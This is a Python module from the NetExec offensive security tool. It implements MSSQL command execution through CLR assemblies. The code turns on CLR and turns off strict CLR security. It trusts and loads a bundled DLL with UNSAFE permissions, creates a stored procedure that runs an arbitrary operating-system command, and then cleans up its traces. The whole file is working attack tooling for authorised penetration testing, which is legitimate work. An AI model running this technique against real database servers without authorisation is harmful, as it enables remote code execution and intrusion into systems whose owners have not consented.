from os import path
from pathlib import Path
from nxc.paths import DATA_PATH
from nxc.helpers.misc import gen_random_string


class CLREXEC:
    def __init__(self, mssql):
        self.mssql = mssql
        self.mssql_conn = mssql.conn
        self.logger = mssql.logger
        self.assembly_name = f"nxc_mssql_{gen_random_string(10)}"
        self.procedure_name = f"nxc_mssql_{gen_random_string(10)}"
        self.backuped_options = {}
        self.assembly_hex = None
        self.classname = "StoredProcedures"
        self.method = "ExecuteCommand"
        self.clr_assembly = path.join(DATA_PATH, "mssql_clr", "default_cmd_assembly.dll")

    def execute(self, command, get_output):
        """Returns the command output on success, or None if the assembly never ran (pre-flight failure)."""
        escaped_command = command.replace("'", "''") if command else ""
        output = ""

        if not Path(self.clr_assembly).is_file():
            self.logger.fail(f"CLR assembly not found: {self.clr_assembly}")
            return None

        with open(self.clr_assembly, "rb") as f:
            data = f.read()
        self.assembly_hex = f"0x{data.hex()}"

        self.mssql.backup_and_enable("advanced options")
        self.mssql.backup_and_enable("clr enabled")
        self.mssql.backup_and_disable("clr strict security")

        self.cleanup_stale()

        trust_query = f"""
        DECLARE @hash VARBINARY(64);
        SELECT @hash = HASHBYTES('SHA2_512', {self.assembly_hex});
        EXEC sp_add_trusted_assembly @hash = @hash, @description = N'{self.assembly_name}';
        """
        self.logger.debug(f"Trusting the assembly: {trust_query}")
        self.mssql_conn.sql_query(trust_query)
        if self.mssql_conn.lastError:
            self.logger.fail(f"Error trusting assembly: {self.mssql_conn.lastError}")
            self.cleanup()
            self.restore_all()
            return None

        # This try/except is mandatory because we have to make sure what we added is deleted
        # And I have had strange time out once, hence the need
        try:
            create_assembly_query = f"""
            CREATE ASSEMBLY [{self.assembly_name}]
                FROM {self.assembly_hex}
                WITH PERMISSION_SET = UNSAFE;
            """
            self.logger.debug(f"Creating assembly: {create_assembly_query}")
            self.mssql_conn.sql_query(create_assembly_query)
            if self.mssql_conn.lastError:
                self.logger.fail(f"Error creating assembly: {self.mssql_conn.lastError}")

            create_proc_query = f"""
            CREATE PROCEDURE [{self.procedure_name}] @cmd NVARCHAR(4000)
                AS EXTERNAL NAME [{self.assembly_name}].[{self.classname}].[{self.method}];
            """
            self.logger.debug(f"Creating procedure: {create_proc_query}")
            self.mssql_conn.sql_query(create_proc_query)
            if self.mssql_conn.lastError:
                self.logger.fail(f"Error creating procedure: {self.mssql_conn.lastError}")

            exec_query = f"EXEC [{self.procedure_name}] @cmd = N'{escaped_command}';"
            self.logger.debug(f"Executing: {exec_query}")
            raw = self.mssql_conn.sql_query(exec_query)
            if self.mssql_conn.lastError:
                self.logger.fail(f"Error executing procedure: {self.mssql_conn.lastError}")

            self.logger.debug(f"Raw results: {raw}")
            if raw and raw[0]:
                first_val = next(iter(raw[0].values()))
                if isinstance(first_val, bytes):
                    output = first_val.decode("cp850").strip()
                elif first_val is not None:
                    output = str(first_val).strip()
        except Exception as e:
            self.logger.fail(f"Error during clrexec execution: {e}")
        finally:
            self.cleanup()
            self.restore_all()
        return output

    def cleanup_stale(self):
        stale_query = f"""
        DECLARE @asm_name SYSNAME, @proc_name SYSNAME;
        DECLARE cur CURSOR FOR
            SELECT name FROM sys.assemblies WHERE name = '{self.assembly_name}';
        OPEN cur;
        FETCH NEXT FROM cur INTO @asm_name;
        WHILE @@FETCH_STATUS = 0
        BEGIN
            SELECT TOP 1 @proc_name = OBJECT_NAME(m.object_id)
            FROM sys.assembly_modules m
            JOIN sys.assemblies a ON m.assembly_id = a.assembly_id
            WHERE a.name = @asm_name;
            IF @proc_name IS NOT NULL
                EXEC('DROP PROCEDURE [' + @proc_name + ']');
            EXEC('DROP ASSEMBLY [' + @asm_name + ']');
            FETCH NEXT FROM cur INTO @asm_name;
        END;
        CLOSE cur;
        DEALLOCATE cur;
        """
        self.logger.debug("Cleaning up stale nxc assemblies")
        self.mssql_conn.sql_query(stale_query)

    def cleanup(self):
        if not self.assembly_hex:
            return

        untrust_query = f"""
        DECLARE @hash VARBINARY(64);
        SELECT @hash = HASHBYTES('SHA2_512', {self.assembly_hex});
        EXEC sp_drop_trusted_assembly @hash = @hash;
        """
        self.logger.debug(f"Untrusting the assembly: {untrust_query}")
        self.mssql_conn.sql_query(untrust_query)
        if self.mssql_conn.lastError:
            self.logger.error(f"Untrusting the assembly failed, artifacts may remain: {self.mssql_conn.lastError}")

        cleanup_query = f"""
        IF OBJECT_ID('{self.procedure_name}') IS NOT NULL
            DROP PROCEDURE [{self.procedure_name}];
        IF EXISTS (SELECT 1 FROM sys.assemblies WHERE name = '{self.assembly_name}')
            DROP ASSEMBLY [{self.assembly_name}];
        """
        self.logger.debug(f"Removing the assembly and the procedure: {cleanup_query}")
        self.mssql_conn.sql_query(cleanup_query)
        if self.mssql_conn.lastError:
            self.logger.error(f"Removing the assembly and the procedure failed, artifacts may remain: {self.mssql_conn.lastError}")

    def restore_all(self):
        self.mssql.restore("clr strict security")
        self.mssql.restore("clr enabled")
        self.mssql.restore("advanced options")
